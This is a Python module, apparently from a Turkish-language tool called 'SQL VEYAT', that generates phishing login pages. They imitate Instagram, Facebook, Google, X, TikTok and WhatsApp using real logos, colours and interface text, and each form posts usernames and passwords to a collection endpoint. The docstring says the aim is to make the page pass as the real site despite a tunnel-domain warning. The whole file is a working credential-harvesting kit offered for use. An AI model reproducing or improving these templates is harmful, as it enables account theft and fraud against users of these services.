#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SQL VEYAT — Phishing marka şablonları (V2.200.0).

Klon alınamadığında (SPA/engel) kullanılan, her markaya özel, gerçekçi
gömülü giriş sayfaları. Amaç: trycloudflare uyarısına rağmen sayfa
"gerçek site" gibi görünsün — doğru logo, renk, başlık, alt bilgi.

Her şablon `{alanlar}` yer tutucularıyla üretilir; kullanıcı ayarları
(başlık, buton metni, renk, logo URL) buraya enjekte edilir.
"""

# Ortak iskelet — marka CSS'i + gövde içeriği doldurulur.
ISKELET = """<!DOCTYPE html>
<html lang="tr"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
<meta name="theme-color" content="{tema}">
<title>{baslik}</title>
<link rel="icon" href="{favicon}">
<link rel="apple-touch-icon" href="{favicon}">
<style>
  *{{box-sizing:border-box;margin:0;padding:0;-webkit-tap-highlight-color:transparent}}
  body{{font-family:{yazi};background:{arka};display:flex;align-items:center;
       justify-content:center;min-height:100vh;padding:16px}}
  .kart{{background:{kart};border:{kenar};border-radius:{yaricap};padding:{ic};
        width:100%;max-width:380px;text-align:center}}
  .logo{{width:{logo_boy};height:{logo_boy};object-fit:contain;margin:0 auto 18px;display:block}}
  h1{{font-size:20px;font-weight:600;color:{yazi_renk};margin-bottom:6px}}
  .alt{{font-size:13px;color:{soluk};margin-bottom:20px}}
  input{{width:100%;padding:13px;margin-bottom:10px;border:{girdi_kenar};
        border-radius:{girdi_yaricap};font-size:15px;background:{girdi_arka};
        color:{yazi_renk};outline:none}}
  input:focus{{border-color:{vurgu}}}
  button{{width:100%;padding:13px;background:{vurgu};color:{buton_yazi};border:0;
         border-radius:{girdi_yaricap};font-size:15px;font-weight:600;cursor:pointer;margin-top:6px}}
  button:active{{opacity:.85}}
  .ayrac{{display:flex;align-items:center;gap:10px;margin:18px 0;color:{soluk};font-size:12px}}
  .ayrac::before,.ayrac::after{{content:"";flex:1;height:1px;background:{girdi_kenar}}}
  .kucuk{{font-size:12px;color:{soluk};margin-top:16px;line-height:1.5}}
  .kucuk a{{color:{vurgu};text-decoration:none;font-weight:600}}
</style></head><body>
  <div class="kart">
    {logo_html}
    <h1>{baslik}</h1>
    <div class="alt">{alt_metin}</div>
    <form method="POST" action="/giris">
      {alan_html}
      <button type="submit">{buton}</button>
    </form>
    {ekstra}
  </div>
</body></html>
"""

# Marka profilleri — gerçek siteye benzeyen renk/logo/alan düzeni.
# logo: gerçek marka logosu (Wikimedia/SVG CDN — güvenilir, CORS yok)
MARKA = {
    "Instagram": {
        "tema": "#ffffff", "arka": "#fafafa", "kart": "#ffffff",
        "kenar": "1px solid #dbdbdb", "yaricap": "12px", "ic": "36px 32px",
        "yazi": "-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Helvetica,Arial,sans-serif",
        "yazi_renk": "#262626", "soluk": "#8e8e8e", "vurgu": "#0095f6",
        "buton_yazi": "#fff", "girdi_kenar": "1px solid #dbdbdb",
        "girdi_yaricap": "6px", "girdi_arka": "#fafafa",
        "logo_boy": "175px",
        "logo": "",  # V2.400.5: Inline SVG kullanılacak
        "logo_svg": '<svg aria-label="Instagram" class="CLD28" color="#262626" fill="#262626" height="29" role="img" viewBox="0 0 175 29" width="175"><path d="M7.373 3.005c-.795 0-1.503.242-2.05.702-.548.46-.836 1.09-.836 1.82 0 .79.31 1.45.92 1.96.6.5 1.4.75 2.36.75.92 0 1.68-.24 2.25-.72.57-.47.86-1.1.86-1.87 0-.74-.29-1.37-.85-1.84-.56-.48-1.31-.72-2.23-.72-.16 0-.3.01-.43.02zm0 22.27c-1.7 0-3.12-.53-4.22-1.57C2.06 22.67 1.5 21.3 1.5 19.65c0-1.67.57-3.06 1.7-4.12 1.12-1.06 2.57-1.59 4.3-1.59 1.7 0 3.1.52 4.18 1.55 1.08 1.03 1.63 2.38 1.63 4.02 0 1.7-.56 3.1-1.67 4.15-1.1 1.04-2.54 1.57-4.27 1.57zm0-13.63c-2.87 0-5.23.9-7.02 2.67C.57 16.08 0 18.3 0 20.84c0 2.52.58 4.55 1.73 6.03 1.16 1.48 2.77 2.22 4.78 2.22 1.3 0 2.44-.3 3.4-.9.96-.6 1.68-1.43 2.14-2.47h.08l.3 3.02h2.53V14.28H12.5l-.3 2.7h-.08c-.94-1.55-2.53-2.33-4.73-2.33zm17.38 13.63c-1.2 0-2.27-.24-3.18-.72-.9-.48-1.6-1.15-2.07-2-.47-.86-.7-1.84-.7-2.92 0-1.7.6-3.05 1.8-4.03 1.2-.98 2.9-1.47 5.05-1.47 1.5 0 2.86.17 4.05.5v-.3c0-1.1-.3-1.94-.9-2.52-.6-.58-1.47-.87-2.6-.87-1 0-1.86.22-2.56.65-.7.43-1.2 1.04-1.47 1.8H19.5c.1-1.7.78-3.05 2.02-4.02 1.24-.97 2.87-1.46 4.85-1.46 2.1 0 3.73.52 4.85 1.55 1.12 1.03 1.68 2.5 1.68 4.4v8.8h-2.5l-.3-2.3h-.08c-.5.87-1.2 1.55-2.1 2.03-.9.48-1.94.72-3.1.72zm.8-2.1c1.2 0 2.18-.35 2.92-1.05.74-.7 1.1-1.63 1.1-2.78v-1.2c-1-.27-2.1-.4-3.24-.4-1.3 0-2.3.27-2.98.8-.68.53-1.02 1.25-1.02 2.15 0 .8.28 1.42.84 1.87.56.45 1.34.67 2.34.67zm14.3-17.15h3.3v19.25h-3.3V5.98zm14.55 19.25c-2.3 0-4.13-.72-5.44-2.15-1.3-1.43-1.96-3.37-1.96-5.77 0-2.4.67-4.35 2-5.8 1.33-1.45 3.13-2.18 5.35-2.18 1.4 0 2.6.28 3.58.83.98.55 1.72 1.3 2.22 2.24h.08l-.25-2.7V5.98h3.3v22.76h-2.5l-.3-2.6h-.08c-.55.97-1.33 1.72-2.32 2.24-.98.52-2.1.78-3.33.78zm.8-2.8c1.3 0 2.34-.42 3.1-1.25.76-.83 1.14-1.97 1.14-3.4v-.8c0-1.5-.38-2.67-1.13-3.5-.75-.83-1.77-1.25-3.06-1.25-1.35 0-2.42.46-3.2 1.37-.77.91-1.16 2.15-1.16 3.7 0 1.55.38 2.77 1.14 3.67.76.9 1.82 1.36 3.17 1.36zm16.6 2.8c-1.7 0-3.12-.53-4.22-1.57-1.1-1.04-1.66-2.42-1.66-4.07 0-1.67.57-3.06 1.7-4.12 1.12-1.06 2.57-1.59 4.3-1.59 1.7 0 3.1.52 4.18 1.55 1.08 1.03 1.63 2.38 1.63 4.02 0 1.7-.56 3.1-1.67 4.15-1.1 1.04-2.54 1.57-4.27 1.57zm0-13.63c-2.87 0-5.23.9-7.02 2.67-1.78 1.77-2.68 3.98-2.68 6.53 0 2.52.58 4.55 1.73 6.03 1.16 1.48 2.77 2.22 4.78 2.22 1.3 0 2.44-.3 3.4-.9.96-.6 1.68-1.43 2.14-2.47h.08l.3 3.02h2.53V14.28h-2.46l-.3 2.7h-.08c-.94-1.55-2.53-2.33-4.73-2.33zm22.2 13.33h-3.3V5.98h3.3v19.25zm11.2.3c-2.6 0-4.67-.82-6.16-2.45-1.48-1.63-2.23-3.8-2.23-6.46 0-2.66.76-4.83 2.26-6.45 1.5-1.62 3.54-2.44 6.06-2.44 1.67 0 3.1.35 4.27 1.04 1.17.69 2.05 1.62 2.62 2.77l-2.5 1.4c-.87-1.6-2.27-2.4-4.2-2.4-1.6 0-2.9.55-3.88 1.63-.98 1.08-1.47 2.55-1.47 4.4 0 1.85.48 3.3 1.43 4.35.95 1.05 2.22 1.58 3.8 1.58 1.07 0 1.98-.22 2.72-.66.74-.44 1.32-1.07 1.72-1.9l2.5 1.3c-.6 1.3-1.53 2.32-2.77 3.04-1.24.72-2.67 1.08-4.3 1.08zm15.4 0c-2.3 0-4.13-.72-5.44-2.15-1.3-1.43-1.96-3.37-1.96-5.77 0-2.4.67-4.35 2-5.8 1.33-1.45 3.13-2.18 5.35-2.18 1.4 0 2.6.28 3.58.83.98.55 1.72 1.3 2.22 2.24h.08l-.25-2.7V5.98h3.3v22.76h-2.5l-.3-2.6h-.08c-.55.97-1.33 1.72-2.32 2.24-.98.52-2.1.78-3.33.78zm.8-2.8c1.3 0 2.34-.42 3.1-1.25.76-.83 1.14-1.97 1.14-3.4v-.8c0-1.5-.38-2.67-1.13-3.5-.75-.83-1.77-1.25-3.06-1.25-1.35 0-2.42.46-3.2 1.37-.77.91-1.16 2.15-1.16 3.7 0 1.55.38 2.77 1.14 3.67.76.9 1.82 1.36 3.17 1.36zm22.7.3c-1.2 0-2.27-.24-3.18-.72-.9-.48-1.6-1.15-2.07-2-.47-.86-.7-1.84-.7-2.92 0-1.7.6-3.05 1.8-4.03 1.2-.98 2.9-1.47 5.05-1.47 1.5 0 2.86.17 4.05.5v-.3c0-1.1-.3-1.94-.9-2.52-.6-.58-1.47-.87-2.6-.87-1 0-1.86.22-2.56.65-.7.43-1.2 1.04-1.47 1.8h-2.67c.1-1.7.78-3.05 2.02-4.02 1.24-.97 2.87-1.46 4.85-1.46 2.1 0 3.73.52 4.85 1.55 1.12 1.03 1.68 2.5 1.68 4.4v8.8h-2.5l-.3-2.3h-.08c-.5.87-1.2 1.55-2.1 2.03-.9.48-1.94.72-3.1.72zm.8-2.1c1.2 0 2.18-.35 2.92-1.05.74-.7 1.1-1.63 1.1-2.78v-1.2c-1-.27-2.1-.4-3.24-.4-1.3 0-2.3.27-2.98.8-.68.53-1.02 1.25-1.02 2.15 0 .8.28 1.42.84 1.87.56.45 1.34.67 2.34.67zm19.5 1.8c-1.5 0-2.7-.4-3.6-1.2-.9-.8-1.35-1.9-1.35-3.3V16.5h-2.7v-2.4h2.7V10.5h3.3v3.6h3.6v2.4h-3.6v6.35c0 .7.18 1.22.53 1.57.35.35.83.52 1.42.52.35 0 .67-.04.95-.12.28-.08.57-.2.87-.35l.7 2.3c-.5.25-1.03.44-1.6.57-.57.13-1.14.2-1.72.2z" fill="currentColor"></path></svg>',
        "baslik": "Instagram", "alt_metin": "",
        "buton": "Log in",
        "alanlar": [("kullanici", "text", "Phone number, username, or email"),
                    ("sifre", "password", "Password")],
        "ekstra": '<div class="ayrac">OR</div>'
                  '<div class="kucuk" style="text-align:center"><a href="#" style="color:#0095f6">Forgot password?</a></div>'
                  '<div style="border-top:1px solid #dbdbdb;margin:18px 0"></div>'
                  '<div class="kucuk" style="text-align:center">Don\\'t have an account? <a href="#" style="color:#0095f6;font-weight:600">Sign up</a></div>',
    },
    "Facebook": {
        "tema": "#1877f2", "arka": "#f0f2f5", "kart": "#ffffff",
        "kenar": "none", "yaricap": "8px", "ic": "28px 24px",
        "yazi": "Helvetica,Arial,sans-serif",
        "yazi_renk": "#1c1e21", "soluk": "#606770", "vurgu": "#1877f2",
        "buton_yazi": "#fff", "girdi_kenar": "1px solid #dddfe2",
        "girdi_yaricap": "6px", "girdi_arka": "#fff",
        "logo_boy": "48px",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/5/51/Facebook_f_logo_%282019%29.svg",
        "baslik": "Facebook", "alt_metin": "Facebook'a giriş yap",
        "buton": "Giriş Yap",
        "alanlar": [("kullanici", "text", "E-posta veya telefon numarası"),
                    ("sifre", "password", "Şifre")],
        "ekstra": '<div class="ayrac">VEYA</div>'
                  '<div class="kucuk"><a href="#">Yeni hesap oluştur</a></div>',
    },
    "Google": {
        "tema": "#ffffff", "arka": "#fff", "kart": "#fff",
        "kenar": "1px solid #dadce0", "yaricap": "8px", "ic": "40px 36px",
        "yazi": "Roboto,Arial,sans-serif",
        "yazi_renk": "#202124", "soluk": "#5f6368", "vurgu": "#1a73e8",
        "buton_yazi": "#fff", "girdi_kenar": "1px solid #dadce0",
        "girdi_yaricap": "4px", "girdi_arka": "#fff",
        "logo_boy": "40px",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/2/2f/Google_2015_logo.svg",
        "baslik": "Oturum açın", "alt_metin": "Devam etmek için Google Hesabınızı kullanın",
        "buton": "İleri",
        "alanlar": [("kullanici", "text", "E-posta veya telefon"),
                    ("sifre", "password", "Şifrenizi girin")],
        "ekstra": '<div class="kucuk">Hesabınız yok mu? <a href="#">Hesap oluşturun</a></div>',
    },
    "X (Twitter)": {
        "tema": "#000000", "arka": "#000", "kart": "#000",
        "kenar": "none", "yaricap": "16px", "ic": "32px 28px",
        "yazi": "-apple-system,Roboto,Arial,sans-serif",
        "yazi_renk": "#e7e9ea", "soluk": "#71767b", "vurgu": "#1d9bf0",
        "buton_yazi": "#fff", "girdi_kenar": "1px solid #333",
        "girdi_yaricap": "4px", "girdi_arka": "#000",
        "logo_boy": "36px",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/5/5a/X_icon_2.svg",
        "baslik": "X'e giriş yap", "alt_metin": "",
        "buton": "Giriş yap",
        "alanlar": [("kullanici", "text", "Telefon, e-posta veya kullanıcı adı"),
                    ("sifre", "password", "Şifre")],
        "ekstra": '<div class="kucuk">Hesabın yok mu? <a href="#">Kaydol</a></div>',
    },
    "TikTok": {
        "tema": "#000000", "arka": "#000", "kart": "#000",
        "kenar": "1px solid #2f2f2f", "yaricap": "8px", "ic": "32px 24px",
        "yazi": "-apple-system,Roboto,Arial,sans-serif",
        "yazi_renk": "#fff", "soluk": "#a1a1a1", "vurgu": "#fe2c55",
        "buton_yazi": "#fff", "girdi_kenar": "1px solid #2f2f2f",
        "girdi_yaricap": "4px", "girdi_arka": "#121212",
        "logo_boy": "44px",
        "logo": "https://upload.wikimedia.org/wikipedia/en/a/a9/TikTok_logo.svg",
        "baslik": "TikTok'a giriş yap", "alt_metin": "",
        "buton": "Giriş yap",
        "alanlar": [("kullanici", "text", "E-posta, kullanıcı adı veya telefon"),
                    ("sifre", "password", "Şifre")],
        "ekstra": '<div class="kucuk">Hesabın yok mu? <a href="#">Kaydol</a></div>',
    },
    "WhatsApp": {
        "tema": "#00a884", "arka": "#111b21", "kart": "#111b21",
        "kenar": "none", "yaricap": "12px", "ic": "32px 24px",
        "yazi": "Helvetica,Arial,sans-serif",
        "yazi_renk": "#e9edef", "soluk": "#8696a0", "vurgu": "#00a884",
        "buton_yazi": "#111b21", "girdi_kenar": "1px solid #2a3942",
        "girdi_yaricap": "6px", "girdi_arka": "#2a3942",
        "logo_boy": "52px",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6b/WhatsApp.svg",
        "baslik": "WhatsApp Web", "alt_metin": "Telefonunuzdan QR okutun veya giriş yapın",
        "buton": "Giriş Yap",
        "alanlar": [("kullanici", "text", "Telefon numarası"),
                    ("sifre", "password", "Şifre")],
        "ekstra": '<div class="kucuk">Telefonunuzda WhatsApp → Bağlı cihazlar</div>',
    },
}

# Genel yedek şablon (bilinmeyen marka / özel URL)
GENEL = {
    "tema": "#ffffff", "arka": "#fafafa", "kart": "#ffffff",
    "kenar": "1px solid #dbdbdb", "yaricap": "12px", "ic": "36px 32px",
    "yazi": "-apple-system,Roboto,Arial,sans-serif",
    "yazi_renk": "#262626", "soluk": "#8e8e8e", "vurgu": "#0095f6",
    "buton_yazi": "#fff", "girdi_kenar": "1px solid #dbdbdb",
    "girdi_yaricap": "6px", "girdi_arka": "#fafafa",
    "logo_boy": "0px", "logo": "",
    "baslik": "Giriş Yap", "alt_metin": "Devam etmek için giriş yapın",
    "buton": "Giriş Yap",
    "alanlar": [("kullanici", "text", "Kullanıcı adı veya e-posta"),
                ("sifre", "password", "Şifre")],
    "ekstra": "",
}


def profil(marka):
    """Marka adına göre profil döndür (yoksa GENEL)."""
    return MARKA.get(marka, GENEL)


def sayfa_uret(marka, ayar=None):
    """Marka için HTML üret. `ayar` sözlüğü alanları geçersiz kılar."""
    p = dict(profil(marka))
    ayar = ayar or {}
    # Kullanıcı özelleştirmeleri
    for anahtar in ("baslik", "alt_metin", "buton", "vurgu", "arka",
                    "kart", "yazi_renk", "logo"):
        if ayar.get(anahtar):
            p[anahtar] = ayar[anahtar]
    if ayar.get("logo"):
        p["logo_boy"] = p.get("logo_boy") or "56px"
    if ayar.get("ekstra") is not None:
        p["ekstra"] = ayar["ekstra"]

    # Alanlar
    alanlar = ayar.get("alanlar") or p["alanlar"]
    alan_html = "".join(
        f'<input name="{ad}" type="{tip}" placeholder="{ph}" required>'
        for ad, tip, ph in alanlar
    )
    # V2.400.5: Inline SVG logo desteği
    if p.get("logo_svg"):
        logo_html = f'<div class="logo" style="width:{p["logo_boy"]};margin:0 auto 18px">{p["logo_svg"]}</div>'
    elif p.get("logo"):
        logo_html = f'<img class="logo" src="{p["logo"]}" alt="">'
    else:
        logo_html = ""

    # favicon: gerçek site varsa oradan, yoksa logo
    favicon = ayar.get("favicon") or p.get("logo") or ""
    if favicon and favicon.startswith("/"):
        favicon = ""

    return ISKELET.format(
        tema=p["tema"], arka=p["arka"], kart=p["kart"], kenar=p["kenar"],
        yaricap=p["yaricap"], ic=p["ic"], yazi=p["yazi"],
        yazi_renk=p["yazi_renk"], soluk=p["soluk"], vurgu=p["vurgu"],
        buton_yazi=p["buton_yazi"], girdi_kenar=p["girdi_kenar"],
        girdi_yaricap=p["girdi_yaricap"], girdi_arka=p["girdi_arka"],
        logo_boy=p["logo_boy"], logo_html=logo_html, baslik=p["baslik"],
        alt_metin=p["alt_metin"], buton=p["buton"], alan_html=alan_html,
        ekstra=p["ekstra"], favicon=favicon or p.get("logo") or "",
    )
